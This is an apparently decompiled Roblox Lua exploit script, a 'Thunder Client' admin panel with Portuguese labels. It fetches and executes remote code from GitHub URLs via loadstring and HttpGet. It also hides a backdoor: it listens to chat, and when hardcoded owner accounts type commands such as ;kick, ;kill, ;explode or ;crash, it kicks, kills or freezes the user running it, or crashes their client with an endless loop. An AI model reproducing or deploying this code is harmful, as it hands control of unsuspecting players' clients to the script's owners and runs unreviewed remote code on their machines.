
local _Players = game:GetService('Players')
local _LocalPlayer = _Players.LocalPlayer
local _ = workspace.CurrentCamera
local _TextChatService = game:GetService('TextChatService')

game:GetService('TeleportService')

local _TweenService = game:GetService('TweenService')

game:GetService('RunService')

local _Debris = game:GetService('Debris')
local u6 = {
    pedrorjgm11 = true,
    mxordz = true,
    wiyvvo_g44509 = true,
}
local u7 = {
    ixi362 = true,
    pgkkj01 = true,
    ruangatto3112 = true,
}

local function u11(p8, p9)
    local _RBXGeneral = _TextChatService.TextChannels:FindFirstChild('RBXGeneral')

    if _RBXGeneral then
        if p9 then
            _RBXGeneral:SendAsync(p8 .. ' ' .. p9)
        else
            _RBXGeneral:SendAsync(p8)
        end
    else
        warn('\26\26 Canal RBXGeneral n\u{fffd}o encontrado!')
    end
end
local function v19(p12)
    if p12 then
        local function u18()
            local _Character = p12.Character

            if _Character then
                local _Head = _Character:FindFirstChild('Head')

                if _Head then
                    local _SpecialTag = _Head:FindFirstChild('SpecialTag')

                    if _SpecialTag then
                        _SpecialTag:Destroy()
                    end

                    local _BillboardGui = Instance.new('BillboardGui')

                    _BillboardGui.Name = 'SpecialTag'
                    _BillboardGui.Size = UDim2.new(0, 200, 0, 50)
                    _BillboardGui.StudsOffset = Vector3.new(0, 3, 0)
                    _BillboardGui.AlwaysOnTop = true
                    _BillboardGui.Adornee = _Head
                    _BillboardGui.Parent = _Head

                    local _TextLabel = Instance.new('TextLabel')

                    _TextLabel.Size = UDim2.new(1, 0, 1, 0)
                    _TextLabel.BackgroundTransparency = 1
                    _TextLabel.Font = Enum.Font.GothamBold
                    _TextLabel.TextScaled = true
                    _TextLabel.TextStrokeTransparency = 0.2
                    _TextLabel.TextStrokeColor3 = Color3.new(0, 0, 0)
                    _TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)

                    if u6[p12.Name:lower()] then
                        _TextLabel.Text = 'Dono'
                    elseif u7[p12.Name] then
                        _TextLabel.Text = 'Admin'
                    else
                        _TextLabel.Text = ''
                    end

                    _TextLabel.Parent = _BillboardGui
                end
            else
                return
            end
        end

        pcall(u18)
        p12.CharacterAdded:Connect(function()
            task.wait(0.4)
            pcall(u18)
        end)
    end
end

local v20, v21, v22 = pairs(_Players:GetPlayers())
local u23 = _TextChatService
local u24 = u6
local u25 = {}

while true do
    local v26

    v22, v26 = v20(v21, v22)

    if v22 == nil then
        break
    end

    v19(v26)
end

_Players.PlayerAdded:Connect(v19)
loadstring(game:HttpGet('https://raw.githubusercontent.com/KarystonDev/Thunder-client-Remake/refs/heads/main/THUNDER%20CLIENT%20OP.txt'))()

local v27 = loadstring(game:HttpGet('https://github.com/Footagesus/WindUI/releases/latest/download/main.lua'))():CreateWindow({
    Title = 'Thunder Client || Painel Admin',
    Icon = 'shield-user',
    Author = 'Ezxx_999',
    Size = UDim2.fromOffset(550, 500),
    Theme = 'Midnight',
})
local v28 = v27:Tab({
    Title = 'Comandos',
    Icon = 'terminal',
    Locked = false,
}):Section({
    Title = 'Admin',
    Icon = 'user-cog',
    Opened = true,
})
local u29 = nil

local function u36()
    local v30 = _Players
    local v31, v32, v33 = ipairs(v30:GetPlayers())
    local v34 = {}

    while true do
        local v35

        v33, v35 = v31(v32, v33)

        if v33 == nil then
            break
        end

        table.insert(v34, v35.Name)
    end

    return v34
end

local u38 = v28:Dropdown({
    Title = 'Selecionar Jogador',
    Values = u36(),
    Value = '',
    Callback = function(p37)
        u29 = p37
    end,
})

_Players.PlayerAdded:Connect(function()
    u38:SetValues(u36())
end)
_Players.PlayerRemoving:Connect(function()
    u38:SetValues(u36())
end)

local v39, v40, v41 = ipairs({
    'kick',
    'kill',
    'killplus',
    'explode',
    'fling',
    'crash',
    'freeze',
    'unfreeze',
    'bring',
    'jail',
    'unjail',
})
local u42 = u29

while true do
    local u43

    v41, u43 = v39(v40, v41)

    if v41 == nil then
        break
    end

    v28:Button({
        Title = u43:upper(),
        Desc = 'Envia ;' .. u43 .. ' no chat para o jogador selecionado',
        Callback = function()
            if u42 then
                u11(';' .. u43, u42)
            else
                warn('Nenhum jogador selecionado!')
            end
        end,
    })
end

v27:Tab({
    Title = 'Verify',
    Icon = 'check',
    Locked = false,
}):Section({
    Title = 'Verificar',
    Icon = 'search',
    Opened = true,
}):Button({
    Title = 'Enviar Verifica\u{fffd}\u{fffd}o',
    Desc = 'Envia ;verifique no chat',
    Callback = function()
        u11(';verifique')
    end,
})

local function u68(p44, p45)
    if u24[p45:lower()] then
        local v46 = _LocalPlayer.Name:lower()
        local _Character2 = _LocalPlayer.Character
        local v48

        if _Character2 then
            v48 = _Character2:FindFirstChildOfClass('Humanoid')
        else
            v48 = _Character2
        end
        if p44:match(';kick%s+' .. v46) then
            _LocalPlayer:Kick('Sauda\u{fffd}\u{fffd}es meu caro || Voc\u{fffd} foi kickado pela arma dourada, refa\u{fffd}a sua hist\u{fffd}ria!')
        end
        if p44:match(';kill%s+' .. v46) and _Character2 then
            _Character2:BreakJoints()
        end
        if p44:match(';killplus%s+' .. v46) and _Character2 then
            _Character2:BreakJoints()

            local _HumanoidRootPart = _Character2:FindFirstChild('HumanoidRootPart')

            if _HumanoidRootPart then
                for _ = 1, 10 do
                    local _Part = Instance.new('Part')

                    _Part.Size = Vector3.new(10, 10, 10)
                    _Part.Anchored = false
                    _Part.CanCollide = false
                    _Part.Material = Enum.Material.Neon
                    _Part.BrickColor = BrickColor.Random()
                    _Part.CFrame = _HumanoidRootPart.CFrame
                    _Part.Parent = workspace

                    local _BodyVelocity = Instance.new('BodyVelocity')

                    _BodyVelocity.Velocity = Vector3.new(math.random(-50, 50), math.random(20, 80), math.random(-50, 50))
                    _BodyVelocity.MaxForce = Vector3.new(100000, 100000, 100000)
                    _BodyVelocity.Parent = _Part

                    game.Debris:AddItem(_Part, 3)
                end
            end
        end

        local v52 = p44:match(';explode%s+' .. v46) and _Character2 and _Character2:FindFirstChild('HumanoidRootPart')

        if v52 then
            local _Explosion = Instance.new('Explosion')

            _Explosion.Position = v52.Position
            _Explosion.BlastRadius = 10
            _Explosion.BlastPressure = 500000
            _Explosion.DestroyJointRadiusPercent = 1
            _Explosion.Parent = workspace
        end
        if p44:match(';fling%s+' .. v46) then
            pcall(function()
                local v54 = _Character2 and _Character2:FindFirstChild('HumanoidRootPart')

                if v54 then
                    local v55 = _TweenService
                    local v56 = {
                        CFrame = CFrame.new(50000, 5000000, 3972823),
                    }

                    v55:Create(v54, TweenInfo.new(2, Enum.EasingStyle.Linear), v56):Play()
                end
            end)
        end
        if p44:match(';crash%s+' .. v46) then
            while true do
                Instance.new('Part').Parent = workspace
            end
        else
            if p44:match(';freeze%s+' .. v46) and v48 then
                u25[v46] = v48.WalkSpeed
                v48.WalkSpeed = 0
            end
            if p44:match(';unfreeze%s+' .. v46) and v48 then
                v48.WalkSpeed = u25[v46] or 16
                u25[v46] = nil
            end
            if p44:match(';verifique') then
                pcall(function()
                    local v57 = math.random(1000, 9999)
                    local _RBXGeneral2 = u23.TextChannels:FindFirstChild('RBXGeneral')

                    if _RBXGeneral2 then
                        _RBXGeneral2:SendAsync('Thunder_##' .. v57)
                    end
                end)
            end
            if p44:match(';bring%s+' .. v46) and _Character2 then
                local _HumanoidRootPart2 = _Character2:FindFirstChild('HumanoidRootPart')

                if _HumanoidRootPart2 and _LocalPlayer.Character and _LocalPlayer.Character:FindFirstChild('HumanoidRootPart') then
                    _HumanoidRootPart2.CFrame = _LocalPlayer.Character.HumanoidRootPart.CFrame * CFrame.new(2, 0, 2)
                end
            end
            if p44:match(';jail%s+' .. v46) and _Character2 then
                local _HumanoidRootPart3 = _Character2:FindFirstChild('HumanoidRootPart')

                if _HumanoidRootPart3 then
                    local _Model = Instance.new('Model', workspace)

                    _Model.Name = _LocalPlayer.Name .. '_Jail'

                    for v62 = -1, 1, 2 do
                        local _Part2 = Instance.new('Part')

                        _Part2.Size = Vector3.new(1, 10, 10)
                        _Part2.Anchored = true
                        _Part2.CFrame = _HumanoidRootPart3.CFrame * CFrame.new(v62 * 5, 0, 0)
                        _Part2.Parent = _Model
                    end
                    for v64 = -1, 1, 2 do
                        local _Part3 = Instance.new('Part')

                        _Part3.Size = Vector3.new(10, 10, 1)
                        _Part3.Anchored = true
                        _Part3.CFrame = _HumanoidRootPart3.CFrame * CFrame.new(0, 0, v64 * 5)
                        _Part3.Parent = _Model
                    end

                    local _Part4 = Instance.new('Part')

                    _Part4.Size = Vector3.new(10, 1, 10)
                    _Part4.Anchored = true
                    _Part4.CFrame = _HumanoidRootPart3.CFrame * CFrame.new(0, 5, 0)
                    _Part4.Parent = _Model
                end
            end

            local v67 = p44:match(';unjail%s+' .. v46) and workspace:FindFirstChild(_LocalPlayer.Name .. '_Jail')

            if v67 then
                v67:Destroy()
            end

            return
        end
    else
        return
    end
end
local function u74()
    local v69, v70, v71 = pairs(u23.TextChannels:GetChildren())

    while true do
        local v72

        v71, v72 = v69(v70, v71)

        if v71 == nil then
            break
        end
        if v72:IsA('TextChannel') then
            v72.MessageReceived:Connect(function(p73)
                if p73.TextSource and p73.Text then
                    u68(p73.Text:lower(), p73.TextSource.Name)
                end
            end)
        end
    end
end

u74()
u23.TextChannels.ChildAdded:Connect(function(p75)
    if p75:IsA('TextChannel') then
        p75.MessageReceived:Connect(function(p76)
            if p76.TextSource and p76.Text then
                u68(p76.Text:lower(), p76.TextSource.Name)
            end
        end)
    end
end)
_LocalPlayer.CharacterAdded:Connect(function()
    task.wait(0.5)
    u74()
end)

local _Sound = Instance.new('Sound', workspace)

_Sound.SoundId = 'rbxassetid://8486683243'
_Sound.Volume = 0.5

_Sound:Play()
_Debris:AddItem(_Sound, 3)
